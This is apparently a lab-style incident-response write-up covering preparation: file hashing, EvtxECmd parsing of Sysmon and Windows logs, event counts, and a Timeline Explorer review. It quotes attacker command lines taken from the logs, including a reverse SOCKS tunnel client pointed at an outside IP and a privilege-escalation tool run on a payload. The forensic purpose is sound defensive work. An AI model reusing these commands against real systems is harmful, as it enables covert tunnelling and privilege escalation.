# Preparation – Tools and Forensic Artifacts

## 1. Overview

Before any analysis, the incident files were listed, hashed, and parsed into formats the investigation tools can read.

Everything below is taken from the five screenshots in `Evidence/01-Preparation/`.

## 2. Incident files

`ls` on the working directory, `C:\Users\user\Desktop\Incident Files`:

| File | Size (bytes) | LastWriteTime |
| --- | ---: | --- |
| `capture.pcapng` | 17,479,060 | 6/21/2022 1:46 AM |
| `sysmon.evtx` | 3,215,360 | 6/21/2022 1:30 AM |
| `windows.evtx` | 1,118,208 | 6/21/2022 1:29 AM |
| `sysmon.csv` | 3,617,463 | 11/3/2026 6:41 PM |
| `windows.csv` | 230,908 | 11/3/2026 6:43 PM |

The two CSV files are output, not evidence. Their timestamps are the day the parsing was done, while the three source files carry the `6/21/2022` timestamps from when they were collected.

Two data sources come out of this: endpoint telemetry (`sysmon.evtx`, `windows.evtx`) and network traffic (`capture.pcapng`).

### Evidence

![Incident files](../../Evidence/01-Preparation/Incident-Files.png.png)

## 3. Integrity hashes

```powershell
Get-FileHash -Algorithm SHA256 .\capture.pcapng
Get-FileHash -Algorithm SHA256 .\sysmon.evtx
Get-FileHash -Algorithm SHA256 .\windows.evtx
```

| File | SHA256 |
| --- | --- |
| `capture.pcapng` | `CB3A1E6ACFB246F256FBFEFDB6F494941AA30A5A7C3F5258C3E63CFA27A23DC6` |
| `sysmon.evtx` | `665DC3519C2C235188201B5A8594FEA205C3BCBC75193363B87D2837ACA3C91F` |
| `windows.evtx` | `D0279D5292BC5825595115032820C978838678F4333B725998CFE9253E186D60` |

The third command failed on its first run with `Cannot find path ... because it does not exist`, then succeeded when retyped. The failure is a typing error in the filename, not a missing file, and the hash above comes from the successful run.

Hashing the artifacts records what was analysed. It does not by itself prove chain of custody, because the hashes were calculated on the analysis machine rather than at collection.

### Evidence

![PCAP SHA256](../../Evidence/01-Preparation/PCAP-SHA256.png.png)

## 4. Parsing the event logs

Both EVTX files were parsed with EvtxECmd 1.0.0 (Eric Zimmerman):

```powershell
.\EvtxECmd.exe -f 'C:\Users\user\Desktop\Incident Files\sysmon.evtx' --csv 'C:\Users\user\Desktop\Incident Files' --csvf sysmon.csv
.\EvtxECmd.exe -f 'C:\Users\user\Desktop\Incident Files\windows.evtx' --csv 'C:\Users\user\Desktop\Incident Files' --csvf windows.csv
```

Both runs printed `Warning: Administrator privileges not found!` and both completed with `Errors: 0` and `Events dropped: 0`.

| Metric | `sysmon.evtx` | `windows.evtx` |
| --- | ---: | ---: |
| Event log records found | 2,559 | 198 |
| Records included | 2,559 | 198 |
| Chunk count | 42 | 2 |
| Stored / Calculated CRC | `EAFDE57A` / `EAFDE57A` | `3E82D226` / `3E82D226` |
| Latest timestamp | 2022-06-20 17:30:35.3630890 | 2022-06-20 17:29:29.5566918 |

The matching stored and calculated CRC on both files is worth noting: the log chunks are internally consistent, which is what you want to see before relying on them.

Both files end within about a minute of each other on `2022-06-20`, which sets the window for the whole incident.

### Evidence

![EvtxECmd results, sysmon](../../Evidence/01-Preparation/EvtxECmd-Results.png.png)

![EvtxECmd results, windows](../../Evidence/01-Preparation/EvtxECmd-Results.png%20(2).png)

## 5. Sysmon event distribution

EvtxECmd's metrics for `sysmon.evtx`:

| Event ID | Count | Event type |
| ---: | ---: | --- |
| 1 | 238 | Process creation |
| 2 | 2 | A process changed a file creation time |
| 3 | 92 | Network connection |
| 5 | 3 | Process terminated |
| 8 | 3 | CreateRemoteThread |
| 11 | 1,024 | File created |
| 12 | 186 | Registry object added or deleted |
| 13 | 869 | Registry value set |
| 15 | 6 | File stream created |
| 22 | 136 | DNS query |

The counts tell you where to spend the time. 238 process creations is a small enough set to read end to end, and the 136 DNS queries and 92 network connections give a matching view from the network side. The three CreateRemoteThread events (ID 8) are few enough to be specific and are worth finding early.

## 6. Timeline Explorer

`sysmon.csv` was loaded into Timeline Explorer 2.0.0.1. A first filter on `Event Id = 1` and `User Name = TEMPEST\benimaru` leaves 80 of the 2,559 rows visible, and the command lines in that view are already the story:

```text
"C:\Windows\system32\whoami.exe"
"C:\Windows\system32\net.exe" users
"C:\Windows\system32\net1 users
"C:\Windows\system32\net.exe" localgroup administrators
"C:\Windows\system32\net1 localgroup administrators
"C:\Windows\system32\net.exe" user benimaru
"C:\Windows\system32\net1 user benimaru
"C:\Windows\system32\NETSTAT.EXE" -ano -p tcp
"C:\Users\benimaru\Downloads\ch.exe" client 167.71.199.191:8080 R:socks
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" whoami /priv
"C:\Windows\system32\whoami.exe" /priv
"C:\Users\benimaru\Downloads\spf.exe" -c C:\ProgramData\final.exe
```

Read as a sequence, these are account and group enumeration, a listening-port check, a SOCKS proxy client pointed at `167.71.199.191:8080`, a privilege check, and a second executable handed a payload path. The account `TEMPEST\benimaru` runs all of it.

### Evidence

![Timeline Explorer](../../Evidence/01-Preparation/Timeline-Analysis.png.png)

## 7. What preparation established

* Three source artifacts, sized and hashed, plus the two parsed CSVs.
* A clean parse of 2,559 Sysmon records and 198 Windows event records, no drops.
* An incident window ending `2022-06-20 17:30`.
* One user account, `TEMPEST\benimaru`, present in the suspicious activity.
* A short list of command lines that point at the rest of the investigation.

The parse only makes the data readable. It does not answer how the machine was entered, which is the next stage.
